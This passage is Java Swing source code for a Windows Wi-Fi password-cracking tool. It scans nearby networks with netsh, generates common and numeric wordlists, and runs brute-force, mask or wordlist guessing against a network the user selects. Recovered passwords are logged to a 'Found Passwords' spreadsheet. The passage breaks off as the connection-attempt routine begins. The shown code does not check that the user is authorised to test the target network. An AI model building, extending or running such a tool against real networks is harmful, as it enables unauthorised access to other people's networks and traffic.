            Iterator<String[]> it = rows.iterator();
            while (it.hasNext()) { String[] r = it.next(); if (r.length > 1 && r[1].equals(ssidKey)) it.remove(); }
            boolean existed = rows.size() != before;
            rows.add(row);
            writeResultRows(rows);
            log((existed ? "Updated spreadsheet entry for \"" + ssidKey + "\"" : "Logged to spreadsheet: " + resultsFile.getName())
                    + " (" + rows.size() + " total)");
        } catch (IOException ex) {
            log("Could not write results spreadsheet: " + ex.getMessage());
        }
    }

    private static String nz(String s) { return s == null ? "" : s; }

    private static String csv(String s) {
        if (s == null) s = "";
        if (s.contains(",") || s.contains("\"") || s.contains("\n") || s.contains("\r"))
            return "\"" + s.replace("\"", "\"\"") + "\"";
        return s;
    }

    private boolean isXlsx() { return resultsFile.getName().toLowerCase().endsWith(".xlsx"); }

    /** Reads existing data rows (header skipped) from the results file (.xlsx or legacy .csv). */
    private List<String[]> readResultRows() {
        if (isXlsx()) return readXlsxRows(resultsFile);
        return readCsvRows(resultsFile);
    }

    private void writeResultRows(List<String[]> rows) throws IOException {
        if (isXlsx()) { writeXlsx(resultsFile, rows); return; }
        writeCsvRows(resultsFile, rows);
    }

    private List<String[]> readCsvRows(File file) {
        List<String[]> rows = new ArrayList<>();
        if (!file.exists()) return rows;
        try (BufferedReader br = new BufferedReader(new InputStreamReader(new FileInputStream(file), StandardCharsets.UTF_8))) {
            String line; boolean first = true;
            while ((line = br.readLine()) != null) {
                if (first) { first = false; if (line.startsWith("﻿")) line = line.substring(1); continue; }
                if (line.trim().isEmpty()) continue;
                rows.add(parseCsvLine(line));
            }
        } catch (IOException ignored) {}
        return rows;
    }

    private void writeCsvRows(File file, List<String[]> rows) throws IOException {
        try (Writer w = new OutputStreamWriter(new FileOutputStream(file, false), StandardCharsets.UTF_8)) {
            w.write('﻿');
            w.write(RESULT_HEADER); w.write("\r\n");
            for (String[] r : rows) {
                StringBuilder sb = new StringBuilder();
                for (int i = 0; i < r.length; i++) { if (i > 0) sb.append(','); sb.append(csv(r[i])); }
                w.write(sb.toString()); w.write("\r\n");
            }
        }
    }

    // ==================== Minimal .xlsx writer/reader (no external libraries) ====================

    private static final String XLSX_CONTENT_TYPES =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
            + "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
            + "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/>"
            + "<Default Extension=\"xml\" ContentType=\"application/xml\"/>"
            + "<Override PartName=\"/xl/workbook.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml\"/>"
            + "<Override PartName=\"/xl/worksheets/sheet1.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml\"/>"
            + "<Override PartName=\"/xl/styles.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml\"/>"
            + "</Types>";

    private static final String XLSX_RELS =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
            + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
            + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"xl/workbook.xml\"/>"
            + "</Relationships>";

    private static final String XLSX_WORKBOOK =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
            + "<workbook xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\" "
            + "xmlns:r=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships\">"
            + "<sheets><sheet name=\"Found Passwords\" sheetId=\"1\" r:id=\"rId1\"/></sheets></workbook>";

    private static final String XLSX_WB_RELS =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
            + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
            + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet\" Target=\"worksheets/sheet1.xml\"/>"
            + "<Relationship Id=\"rId2\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles\" Target=\"styles.xml\"/>"
            + "</Relationships>";

    private static final String XLSX_STYLES =
            "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
            + "<styleSheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\">"
            + "<fonts count=\"2\">"
            + "<font><sz val=\"11\"/><name val=\"Calibri\"/></font>"
            + "<font><b/><sz val=\"11\"/><color rgb=\"FFFFFFFF\"/><name val=\"Calibri\"/></font>"
            + "</fonts>"
            + "<fills count=\"3\">"
            + "<fill><patternFill patternType=\"none\"/></fill>"
            + "<fill><patternFill patternType=\"gray125\"/></fill>"
            + "<fill><patternFill patternType=\"solid\"><fgColor rgb=\"FF2F6FED\"/><bgColor indexed=\"64\"/></patternFill></fill>"
            + "</fills>"
            + "<borders count=\"1\"><border><left/><right/><top/><bottom/><diagonal/></border></borders>"
            + "<cellStyleXfs count=\"1\"><xf numFmtId=\"0\" fontId=\"0\" fillId=\"0\" borderId=\"0\"/></cellStyleXfs>"
            + "<cellXfs count=\"2\">"
            + "<xf numFmtId=\"0\" fontId=\"0\" fillId=\"0\" borderId=\"0\" xfId=\"0\"/>"
            + "<xf numFmtId=\"0\" fontId=\"1\" fillId=\"2\" borderId=\"0\" xfId=\"0\" applyFont=\"1\" applyFill=\"1\" applyAlignment=\"1\"><alignment vertical=\"center\"/></xf>"
            + "</cellXfs>"
            + "<cellStyles count=\"1\"><cellStyle name=\"Normal\" xfId=\"0\" builtinId=\"0\"/></cellStyles>"
            + "</styleSheet>";

    private void writeXlsx(File file, List<String[]> dataRows) throws IOException {
        String[] header = RESULT_HEADER.split(",");
        int nCols = header.length;
        int[] widths = {21, 24, 20, 18, 14, 10, 9, 20, 22};

        List<String[]> all = new ArrayList<>();
        all.add(header);
        all.addAll(dataRows);

        StringBuilder sh = new StringBuilder();
        sh.append("<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>");
        sh.append("<worksheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\">");
        sh.append("<sheetViews><sheetView workbookViewId=\"0\">");
        sh.append("<pane ySplit=\"1\" topLeftCell=\"A2\" activePane=\"bottomLeft\" state=\"frozen\"/>");
        sh.append("</sheetView></sheetViews>");
        sh.append("<sheetFormatPr defaultRowHeight=\"15\"/>");
        sh.append("<cols>");
        for (int c = 0; c < nCols; c++) {
            int wdt = c < widths.length ? widths[c] : 14;
            sh.append("<col min=\"").append(c + 1).append("\" max=\"").append(c + 1)
              .append("\" width=\"").append(wdt).append("\" customWidth=\"1\"/>");
        }
        sh.append("</cols><sheetData>");
        for (int r = 0; r < all.size(); r++) {
            String[] rd = all.get(r);
            int style = (r == 0) ? 1 : 0;
            sh.append("<row r=\"").append(r + 1).append("\"");
            if (r == 0) sh.append(" ht=\"20\" customHeight=\"1\"");
            sh.append(">");
            for (int c = 0; c < nCols; c++) {
                String val = c < rd.length ? nz(rd[c]) : "";
                sh.append("<c r=\"").append(colLetter(c)).append(r + 1)
                  .append("\" t=\"inlineStr\" s=\"").append(style).append("\"><is><t xml:space=\"preserve\">")
                  .append(escapeXml(val)).append("</t></is></c>");
            }
            sh.append("</row>");
        }
        sh.append("</sheetData>");
        sh.append("<autoFilter ref=\"A1:").append(colLetter(nCols - 1)).append(all.size()).append("\"/>");
        sh.append("</worksheet>");

        try (ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(file))) {
            zipPut(zos, "[Content_Types].xml", XLSX_CONTENT_TYPES);
            zipPut(zos, "_rels/.rels", XLSX_RELS);
            zipPut(zos, "xl/workbook.xml", XLSX_WORKBOOK);
            zipPut(zos, "xl/_rels/workbook.xml.rels", XLSX_WB_RELS);
            zipPut(zos, "xl/styles.xml", XLSX_STYLES);
            zipPut(zos, "xl/worksheets/sheet1.xml", sh.toString());
        }
    }

    private static void zipPut(ZipOutputStream zos, String name, String content) throws IOException {
        zos.putNextEntry(new ZipEntry(name));
        zos.write(content.getBytes(StandardCharsets.UTF_8));
        zos.closeEntry();
    }

    private static String colLetter(int idx0) {
        StringBuilder sb = new StringBuilder();
        int n = idx0;
        do { sb.insert(0, (char) ('A' + n % 26)); n = n / 26 - 1; } while (n >= 0);
        return sb.toString();
    }

    /** Reads data rows (header dropped) from one of our inline-string .xlsx files. */
    private List<String[]> readXlsxRows(File file) {
        List<String[]> rows = new ArrayList<>();
        if (!file.exists()) return rows;
        try (ZipFile zf = new ZipFile(file)) {
            ZipEntry e = zf.getEntry("xl/worksheets/sheet1.xml");
            if (e == null) return rows;
            String xml;
            try (InputStream is = zf.getInputStream(e)) {
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                byte[] buf = new byte[8192]; int n;
                while ((n = is.read(buf)) != -1) bos.write(buf, 0, n);
                xml = new String(bos.toByteArray(), StandardCharsets.UTF_8);
            }
            Matcher rm = Pattern.compile("<row[^>]*>(.*?)</row>", Pattern.DOTALL).matcher(xml);
            while (rm.find()) {
                String rowXml = rm.group(1);
                List<String> cells = new ArrayList<>();
                Matcher cm = Pattern.compile("<t[^>]*>(.*?)</t>", Pattern.DOTALL).matcher(rowXml);
                while (cm.find()) cells.add(unescapeXml(cm.group(1)));
                rows.add(cells.toArray(new String[0]));
            }
        } catch (IOException ignored) {}
        if (!rows.isEmpty()) rows.remove(0); // drop header row
        return rows;
    }

    private static String unescapeXml(String s) {
        if (s == null) return "";
        return s.replace("&lt;", "<").replace("&gt;", ">")
                .replace("&quot;", "\"").replace("&apos;", "'").replace("&amp;", "&");
    }

    /** One-time conversion of a legacy found_passwords.csv into the new .xlsx. */
    private void migrateLegacyResults() {
        if (!isXlsx() || resultsFile.exists()) return;
        File legacy = new File("found_passwords.csv");
        if (!legacy.exists()) return;
        try {
            List<String[]> rows = readCsvRows(legacy);
            writeXlsx(resultsFile, rows);
        } catch (IOException ignored) {}
    }

    private static String[] parseCsvLine(String line) {
        List<String> out = new ArrayList<>();
        StringBuilder cur = new StringBuilder();
        boolean inQ = false;
        for (int i = 0; i < line.length(); i++) {
            char c = line.charAt(i);
            if (inQ) {
                if (c == '"') {
                    if (i + 1 < line.length() && line.charAt(i + 1) == '"') { cur.append('"'); i++; }
                    else inQ = false;
                } else cur.append(c);
            } else {
                if (c == '"') inQ = true;
                else if (c == ',') { out.add(cur.toString()); cur.setLength(0); }
                else cur.append(c);
            }
        }
        out.add(cur.toString());
        return out.toArray(new String[0]);
    }

    private int countResultRows() {
        if (!resultsFile.exists()) return 0;
        int rows = 0;
        try (BufferedReader br = new BufferedReader(new InputStreamReader(new FileInputStream(resultsFile), StandardCharsets.UTF_8))) {
            String l; boolean first = true;
            while ((l = br.readLine()) != null) {
                if (first) { first = false; continue; } // header
                if (!l.trim().isEmpty()) rows++;
            }
        } catch (IOException ignored) {}
        return rows;
    }

    private void openResultsFile() {
        if (!resultsFile.exists()) {
            JOptionPane.showMessageDialog(this,
                    "No results yet — the spreadsheet is created automatically when a password is found.",
                    "Results Spreadsheet", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        try {
            Desktop.getDesktop().open(resultsFile);
            log("Opened results spreadsheet: " + resultsFile.getName());
        } catch (Exception ex) {
            JOptionPane.showMessageDialog(this, "Could not open the file:\n" + resultsFile.getAbsolutePath()
                    + "\n\n" + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
        }
    }

    private void chooseResultsFile() {
        JFileChooser chooser = new JFileChooser(resultsFile.getParentFile() != null ? resultsFile.getParentFile() : new File("."));
        chooser.setDialogTitle("Set Results Spreadsheet File");
        chooser.setFileFilter(new javax.swing.filechooser.FileNameExtensionFilter("Excel / CSV spreadsheet", "xlsx", "csv"));
        chooser.setSelectedFile(resultsFile);
        if (chooser.showSaveDialog(this) == JFileChooser.APPROVE_OPTION) {
            File sel = chooser.getSelectedFile();
            String ln = sel.getName().toLowerCase();
            if (!ln.endsWith(".xlsx") && !ln.endsWith(".csv")) sel = new File(sel.getAbsolutePath() + ".xlsx");
            resultsFile = sel;
            log("Results spreadsheet set to: " + resultsFile.getAbsolutePath());
        }
    }

    private void generateCommonWordlist() {
        String[] common = COMMON_PWS;
        JFileChooser chooser = new JFileChooser(".");
        chooser.setSelectedFile(new File("common_wordlist.txt"));
        if (chooser.showSaveDialog(this) == JFileChooser.APPROVE_OPTION) {
            File f = chooser.getSelectedFile();
            try (Writer w = new OutputStreamWriter(new FileOutputStream(f), StandardCharsets.UTF_8)) {
                for (String s : common) w.write(s + System.lineSeparator());
                log("Generated common wordlist (" + common.length + " entries): " + f.getName());
                wordlistField.setText(f.getAbsolutePath());
                lastWordlistModified = -1;
                recomputeEstimate();
            } catch (IOException ex) {
                JOptionPane.showMessageDialog(this, "Could not write file: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
            }
        }
    }

    private void generateNumericWordlist() {
        String input = (String) JOptionPane.showInputDialog(this,
                "Number of digits (e.g. 4 generates 0000-9999):", "Generate Numeric Wordlist",
                JOptionPane.QUESTION_MESSAGE, null, null, "4");
        if (input == null) return;
        int digits;
        try { digits = Integer.parseInt(input.trim()); } catch (NumberFormatException e) {
            JOptionPane.showMessageDialog(this, "Please enter a whole number.", "Invalid Input", JOptionPane.WARNING_MESSAGE);
            return;
        }
        if (digits < 1 || digits > 8) {
            JOptionPane.showMessageDialog(this, "Choose between 1 and 8 digits.", "Out of Range", JOptionPane.WARNING_MESSAGE);
            return;
        }
        long count = (long) Math.pow(10, digits);
        if (count > 10_000_000L) {
            int ok = JOptionPane.showConfirmDialog(this,
                    "This will create " + count + " lines. Continue?", "Large File", JOptionPane.OK_CANCEL_OPTION);
            if (ok != JOptionPane.OK_OPTION) return;
        }
        JFileChooser chooser = new JFileChooser(".");
        chooser.setSelectedFile(new File("numeric_" + digits + "digit.txt"));
        if (chooser.showSaveDialog(this) != JFileChooser.APPROVE_OPTION) return;
        File f = chooser.getSelectedFile();
        final int fd = digits;
        setStatus("Generating", ACCENT);
        new Thread(() -> {
            try (BufferedWriter w = new BufferedWriter(new OutputStreamWriter(new FileOutputStream(f), StandardCharsets.UTF_8))) {
                String fmt = "%0" + fd + "d";
                long max = (long) Math.pow(10, fd);
                for (long i = 0; i < max; i++) { w.write(String.format(fmt, i)); w.write('\n'); }
                log("Generated numeric wordlist (" + max + " entries): " + f.getName());
                SwingUtilities.invokeLater(() -> {
                    wordlistField.setText(f.getAbsolutePath());
                    lastWordlistModified = -1;
                    recomputeEstimate();
                    setStatus("Ready", TEXT_SECONDARY);
                });
            } catch (IOException ex) {
                log("Error generating wordlist: " + ex.getMessage());
                setStatus("Error", ACCENT_ERROR);
            }
        }).start();
    }

    private void disconnectWifi() {
        setStatus("Disconnecting", ACCENT_WARN);
        new Thread(() -> {
            try {
                runQuietCommand("netsh", "wlan", "disconnect");
                log("Disconnected from Wi-Fi.");
                setStatus("Disconnected", TEXT_SECONDARY);
            } catch (Exception ex) {
                log("Disconnect error: " + ex.getMessage());
                setStatus("Error", ACCENT_ERROR);
            }
        }).start();
    }

    private void pingGatewayTool() {
        setStatus("Pinging", ACCENT);
        new Thread(() -> {
            String gw = lastGateway;
            if (gw == null || gw.isEmpty()) gw = parseWifiIp()[1];
            if (gw == null || gw.isEmpty()) {
                log("Ping gateway: no gateway found (not connected?).");
                setStatus("Ready", TEXT_SECONDARY);
                return;
            }
            final String g = gw;
            String out = runCapture("ping", "-n", "4", g);
            Matcher m = Pattern.compile("Average = (\\d+ms)").matcher(out);
            String avg = m.find() ? m.group(1) : "n/a";
            log("Ping " + g + " → average " + avg);
            setStatus("Ready", TEXT_SECONDARY);
            SwingUtilities.invokeLater(() -> JOptionPane.showMessageDialog(this,
                    "Gateway: " + g + "\nAverage round-trip: " + avg,
                    "Ping Gateway", JOptionPane.INFORMATION_MESSAGE));
        }).start();
    }

    private void flushDnsTool() {
        new Thread(() -> {
            try {
                runQuietCommand("ipconfig", "/flushdns");
                log("DNS resolver cache flushed.");
            } catch (Exception ex) { log("Flush DNS error: " + ex.getMessage()); }
        }).start();
    }

    private void openWifiSettings() {
        try {
            new ProcessBuilder("cmd.exe", "/c", "start", "ms-settings:network-wifi").start();
            log("Opened Windows Wi-Fi settings.");
        } catch (Exception ex) { log("Could not open settings: " + ex.getMessage()); }
    }

    private void togglePause() {
        paused = !paused;
        if (paused) {
            pauseButton.setText(t("btn.resume"));
            pauseButton.setIcon(new VectorIcon(VectorIcon.Kind.PLAY, 13, null));
            setStatus("Paused", ACCENT_WARN);
            log("Testing paused.");
        } else {
            pauseButton.setText(t("btn.pause"));
            pauseButton.setIcon(new VectorIcon(VectorIcon.Kind.PAUSE, 13, null));
            setStatus("Testing", ACCENT);
            log("Testing resumed.");
        }
    }

    private void browseWordlist() {
        JFileChooser chooser = new JFileChooser(".");
        chooser.setFileFilter(new javax.swing.filechooser.FileNameExtensionFilter("Text files", "txt"));
        if (chooser.showOpenDialog(this) == JFileChooser.APPROVE_OPTION) {
            wordlistField.setText(chooser.getSelectedFile().getAbsolutePath());
            lastWordlistModified = -1;
            recomputeEstimate();
        }
    }

    private void editWordlist() {
        String path = wordlistField != null ? wordlistField.getText().trim() : "wordlist.txt";
        if (path.isEmpty()) { path = "wordlist.txt"; if (wordlistField != null) wordlistField.setText(path); }
        File file = new File(path);
        if (!file.exists()) {
            try { file.createNewFile(); log("Created new wordlist file: " + file.getName()); }
            catch (IOException ex) { JOptionPane.showMessageDialog(this, "Could not create file: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE); return; }
        }
        try {
            if (Desktop.isDesktopSupported() && Desktop.getDesktop().isSupported(Desktop.Action.EDIT)) {
                Desktop.getDesktop().edit(file);
            } else if (Desktop.isDesktopSupported() && Desktop.getDesktop().isSupported(Desktop.Action.OPEN)) {
                Desktop.getDesktop().open(file);
            } else {
                new ProcessBuilder("notepad.exe", file.getAbsolutePath()).start();
            }
            log("Opened wordlist in editor: " + file.getName() + " (auto-sync active)");
        } catch (Exception ex) {
            try { new ProcessBuilder("notepad.exe", file.getAbsolutePath()).start();
                log("Opened wordlist in Notepad: " + file.getName() + " (auto-sync active)");
            } catch (Exception ex2) {
                JOptionPane.showMessageDialog(this, "Could not open editor: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
            }
        }
    }

    private void syncWordlist(boolean logIfChanged) {
        if (startButton != null && !startButton.isEnabled()) return;
        if (!usesWordlist()) return;
        String path = wordlistField != null ? wordlistField.getText().trim() : "wordlist.txt";
        if (path.isEmpty()) path = "wordlist.txt";
        File file = new File(path);
        if (file.exists() && file.isFile()) {
            long mod = file.lastModified();
            if (mod != lastWordlistModified) {
                lastWordlistModified = mod;
                recomputeEstimate();
                if (logIfChanged) log("Wordlist auto-synced.");
            }
        }
    }

    private void applyNetworkFilter() {
        String q = filterField != null ? filterField.getText().trim().toLowerCase() : "";
        WiFiNetwork selected = networkJList.getSelectedValue();
        networkListModel.clear();
        for (WiFiNetwork n : allNetworks) {
            if (q.isEmpty() || (n.ssid != null && n.ssid.toLowerCase().contains(q))) {
                networkListModel.addElement(n);
            }
        }
        if (selected != null) networkJList.setSelectedValue(selected, true);
    }

    /**
     * Returns true if the system has a usable Wi-Fi adapter. Detects absence language-independently
     * by the lack of any interface Name/State line in `netsh wlan show interfaces`.
     */
    private boolean isWifiAvailable() {
        String out = netshCapture("netsh wlan show interfaces");
        boolean hasIface = Pattern.compile("(?im)^\\s*(Name|State|SSID)\\s*:").matcher(out).find();
        return hasIface;
    }

    private void showNoWifiDialog() {
        SwingUtilities.invokeLater(() -> {
            setStatus(t("st.nowifi"), ACCENT_ERROR);
            JOptionPane.showMessageDialog(this, t("noadapter.msg"), t("noadapter.title"), JOptionPane.WARNING_MESSAGE);
        });
    }

    private void scanNetworks() {
        scanButton.setEnabled(false);
        allNetworks.clear();
        networkListModel.clear();
        log("Scanning Wi-Fi networks...");
        setStatus("Scanning", ACCENT);
        new Thread(() -> {
            try {
                if (!isWifiAvailable()) {
                    log("No Wi-Fi adapter detected on this system.");
                    showNoWifiDialog();
                    SwingUtilities.invokeLater(this::refreshRadar);
                    return;
                }
                List<WiFiNetwork> networks = scanNetworksInternal();
                if (networks.isEmpty()) {
                    log("No Wi-Fi networks found.");
                    setStatus("No networks", ACCENT_WARN);
                    SwingUtilities.invokeLater(this::refreshRadar);
                } else {
                    allNetworks.addAll(networks);
                    SwingUtilities.invokeLater(() -> { applyNetworkFilter(); refreshRadar(); });
                    log("Scan complete. Found " + networks.size() + " network(s). Select one to begin.");
                    setStatus("Found " + networks.size() + " networks", ACCENT_SUCCESS);
                }
            } catch (Exception ex) {
                log("Error scanning networks: " + ex.getMessage());
                setStatus("Scan error", ACCENT_ERROR);
            } finally {
                SwingUtilities.invokeLater(() -> scanButton.setEnabled(true));
            }
        }).start();
    }

    private void startTesting() {
        WiFiNetwork selectedNetwork = networkJList.getSelectedValue();
        if (selectedNetwork == null) {
            JOptionPane.showMessageDialog(this, "Please select a Wi-Fi network first.", "No Network Selected", JOptionPane.WARNING_MESSAGE);
            return;
        }
        Candidates candidates = buildCandidates();
        if (candidates == null) {
            String msg;
            if (usesWordlist()) msg = "Wordlist file not found: " + wordlistField.getText().trim();
            else if (MODE_BRUTE.equals(currentMode())) msg = "Select at least one character set and ensure min length ≤ max length.";
            else msg = "Enter a valid mask pattern.";
            JOptionPane.showMessageDialog(this, msg, "Cannot Start", JOptionPane.WARNING_MESSAGE);
            return;
        }
        candidates = applyAlgorithm(candidates, selectedNetwork);
        long total = candidates.total();
        if (total == 0) {
            JOptionPane.showMessageDialog(this, "No password candidates to test.", "Empty", JOptionPane.WARNING_MESSAGE);
            return;
        }
        totalPasswords = (int) Math.min(total, Integer.MAX_VALUE);

        testedPasswords = 0;
        stopRequested = false;
        paused = false;
        foundPassword = null;
        foundSsid = null;
        startTime = System.currentTimeMillis();

        final long fTotal = total;
        SwingUtilities.invokeLater(() -> {
            totalLabel.setText(fmtCount(fTotal));
            doneLabel.setText("0");
            remainingLabel.setText(fmtCount(fTotal));
            elapsedLabel.setText("00:00:00");
            etaLabel.setText("--:--:--");
            speedLabel.setText("0/min");
            progressBar.setValue(0);
            progressBar.setString("0%");
            progressBar.setForeground(ACCENT);
            currentPasswordLabel.setText(" ");
            if (saveFoundItem != null) saveFoundItem.setEnabled(false);
            pauseButton.setText(t("btn.pause"));
            pauseButton.setIcon(new VectorIcon(VectorIcon.Kind.PAUSE, 13, null));
        });

        startButton.setEnabled(false);
        scanButton.setEnabled(false);
        stopButton.setEnabled(true);
        pauseButton.setEnabled(true);
        setStatus("Testing", ACCENT);
        setCrackingTarget(selectedNetwork.ssid, "Cracking", ACCENT);
        uiTimer.start();

        final String modeStr = currentMode();
        String algoStr = algoCombo != null ? algoCombo.getSelectedItem().toString() : "Sequential";
        log("Mode: " + modeStr + "  |  Algorithm: " + algoStr + "  |  Target: " + selectedNetwork.ssid);
        log("Candidates: " + fmtCount(total));

        final Candidates runCandidates = candidates;
        new Thread(() -> {
            try {
                boolean success = tryPasswords(selectedNetwork, runCandidates);
                uiTimer.stop();
                updateTimerLabels();
                if (stopRequested) {
                    log("Testing stopped by user after " + testedPasswords + " candidates.");
                    setStatus("Stopped", ACCENT_WARN);
                    setCrackingTarget(selectedNetwork.ssid, "Stopped", ACCENT_WARN);
                } else if (success) {
                    foundSsid = selectedNetwork.ssid;
                    log("[OK] Password found and connected successfully!");
                    setStatus("Connected", ACCENT_SUCCESS);
                    setCrackingTarget(selectedNetwork.ssid, "Connected", ACCENT_SUCCESS);
                    appendResult(selectedNetwork, foundPassword, modeStr);
                    SwingUtilities.invokeLater(() -> {
                        progressBar.setForeground(ACCENT_SUCCESS);
                        if (saveFoundItem != null) saveFoundItem.setEnabled(true);
                    });
                    JOptionPane.showMessageDialog(this,
                            "Password found for \"" + selectedNetwork.ssid + "\":\n\n    " + foundPassword
                            + "\n\nSaved to spreadsheet: " + resultsFile.getName()
                            + "\n(File → Open Results Spreadsheet)",
                            "Success", JOptionPane.INFORMATION_MESSAGE);
                } else {
                    log("[X] Password not found.");
                    setStatus("Not found", ACCENT_ERROR);
                    setCrackingTarget(selectedNetwork.ssid, "Not found", ACCENT_ERROR);
                    SwingUtilities.invokeLater(() -> progressBar.setForeground(ACCENT_ERROR));
                    JOptionPane.showMessageDialog(this, "Password not found in the candidate set.", "Failure", JOptionPane.INFORMATION_MESSAGE);
                }
            } catch (Exception ex) {
                uiTimer.stop();
                log("Error during password testing: " + ex.getMessage());
                setStatus("Error", ACCENT_ERROR);
                JOptionPane.showMessageDialog(this, "Error: " + ex.getMessage(), "Error", JOptionPane.ERROR_MESSAGE);
            } finally {
                SwingUtilities.invokeLater(() -> {
                    startButton.setEnabled(true);
                    scanButton.setEnabled(true);
                    stopButton.setEnabled(false);
                    pauseButton.setEnabled(false);
                    pauseButton.setText(t("btn.pause"));
                    pauseButton.setIcon(new VectorIcon(VectorIcon.Kind.PAUSE, 13, null));
                    currentPasswordLabel.setText(" ");
                });
            }
        }).start();
    }

    // ==================== Stats/Timer Updates ====================

    private void updateTimerLabels() {
        long elapsed = System.currentTimeMillis() - startTime;
        String elapsedStr = formatDuration(elapsed);
        int done = testedPasswords;
        int remain = totalPasswords - done;
        double pct = totalPasswords > 0 ? (done * 100.0 / totalPasswords) : 0;
        double minutes = elapsed / 60000.0;
        double speed = minutes > 0 ? done / minutes : 0;
        String etaStr = "--:--:--";
        if (done > 0 && remain > 0) etaStr = formatDuration((elapsed / done) * (long) remain);
        else if (remain == 0) etaStr = "00:00:00";

        final String fElapsed = elapsedStr, fEta = etaStr;
        final String fSpeed = String.format("%.1f/min", speed);
        final int fDone = done, fRemain = remain, fPct = (int) pct;
        SwingUtilities.invokeLater(() -> {
            elapsedLabel.setText(fElapsed);
            etaLabel.setText(fEta);
            speedLabel.setText(fSpeed);
            doneLabel.setText(fmtCount(fDone));
            remainingLabel.setText(fmtCount(fRemain));
            progressBar.setValue(fPct);
            progressBar.setString(fPct + "%");
        });
    }

    private String formatDuration(long millis) {
        long totalSec = millis / 1000;
        return String.format("%02d:%02d:%02d", totalSec / 3600, (totalSec % 3600) / 60, totalSec % 60);
    }

    private int countPasswords(File wordlist) throws IOException {
        int count = 0;
        try (BufferedReader br = new BufferedReader(new FileReader(wordlist))) {
            String line;
            while ((line = br.readLine()) != null) if (!line.trim().isEmpty()) count++;
        }
        return count;
    }

    // --- Core logic methods below ---

    private static String toHex(String str) {
        StringBuilder sb = new StringBuilder();
        for (byte b : str.getBytes(StandardCharsets.UTF_8)) sb.append(String.format("%02X", b));
        return sb.toString();
    }

    private static String escapeXml(String str) {
        if (str == null) return "";
        return str.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                  .replace("\"", "&quot;").replace("'", "&apos;");
    }

    private List<WiFiNetwork> scanNetworksInternal() throws IOException, InterruptedException {
        List<WiFiNetwork> networks = new ArrayList<>();
        ProcessBuilder pb = new ProcessBuilder("cmd.exe", "/c", "chcp 65001 >nul && netsh wlan show networks mode=bssid");
        Process process = pb.start();
        BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), StandardCharsets.UTF_8));
        String line;
        String currentSSID = null, auth = null, encryption = null, signal = null;
        String bssid = null, radio = null, band = null, channel = null;
        Pattern ssidPattern = Pattern.compile("^SSID \\d+ : (.+)$");
        Pattern authPattern = Pattern.compile("^Authentication\\s+: (.+)$");
        Pattern encryptionPattern = Pattern.compile("^Encryption\\s+: (.+)$");
        Pattern signalPattern = Pattern.compile("^Signal\\s+: (.+)$");
        Pattern bssidPattern = Pattern.compile("^BSSID \\d+\\s+: (.+)$");
        Pattern radioPattern = Pattern.compile("^Radio type\\s+: (.+)$");
        Pattern bandPattern = Pattern.compile("^Band\\s+: (.+)$");
        Pattern channelPattern = Pattern.compile("^Channel\\s+: (.+)$");
        while ((line = reader.readLine()) != null) {
            line = line.trim();
            Matcher m;
            m = ssidPattern.matcher(line);
            if (m.find()) {
                if (currentSSID != null && !currentSSID.isEmpty()) {
                    WiFiNetwork n = new WiFiNetwork(currentSSID, auth, encryption, signal);
                    n.bssid = bssid; n.radio = radio; n.band = band; n.channel = channel;
                    networks.add(n);
                }
                currentSSID = m.group(1).trim();
                auth = null; encryption = null; signal = null;
                bssid = null; radio = null; band = null; channel = null;
                continue;
            }
            m = authPattern.matcher(line);
            if (m.find()) { auth = m.group(1).trim(); continue; }
            m = encryptionPattern.matcher(line);
            if (m.find()) { encryption = m.group(1).trim(); continue; }
            m = bssidPattern.matcher(line);
            if (m.find() && bssid == null) { bssid = m.group(1).trim(); continue; }
            m = signalPattern.matcher(line);
            if (m.find() && signal == null) { signal = m.group(1).trim(); continue; }
            m = radioPattern.matcher(line);
            if (m.find() && radio == null) { radio = m.group(1).trim(); continue; }
            m = bandPattern.matcher(line);
            if (m.find() && band == null) { band = m.group(1).trim(); continue; }
            m = channelPattern.matcher(line);
            if (m.find() && channel == null) { channel = m.group(1).trim(); }
        }
        if (currentSSID != null && !currentSSID.isEmpty()) {
            WiFiNetwork n = new WiFiNetwork(currentSSID, auth, encryption, signal);
            n.bssid = bssid; n.radio = radio; n.band = band; n.channel = channel;
            networks.add(n);
        }
        process.waitFor();
        return networks;
    }

    private boolean tryPasswords(WiFiNetwork network, Candidates candidates) throws IOException, InterruptedException {
        String tempProfileName = "WiFiTester_Temp";
        Path tempProfile = Files.createTempFile("wifi-profile-", ".xml");
        double timeoutSec = DEFAULT_TIMEOUT_SEC;
        int maxPollMs = Math.max(50, (int) (timeoutSec * 1000));
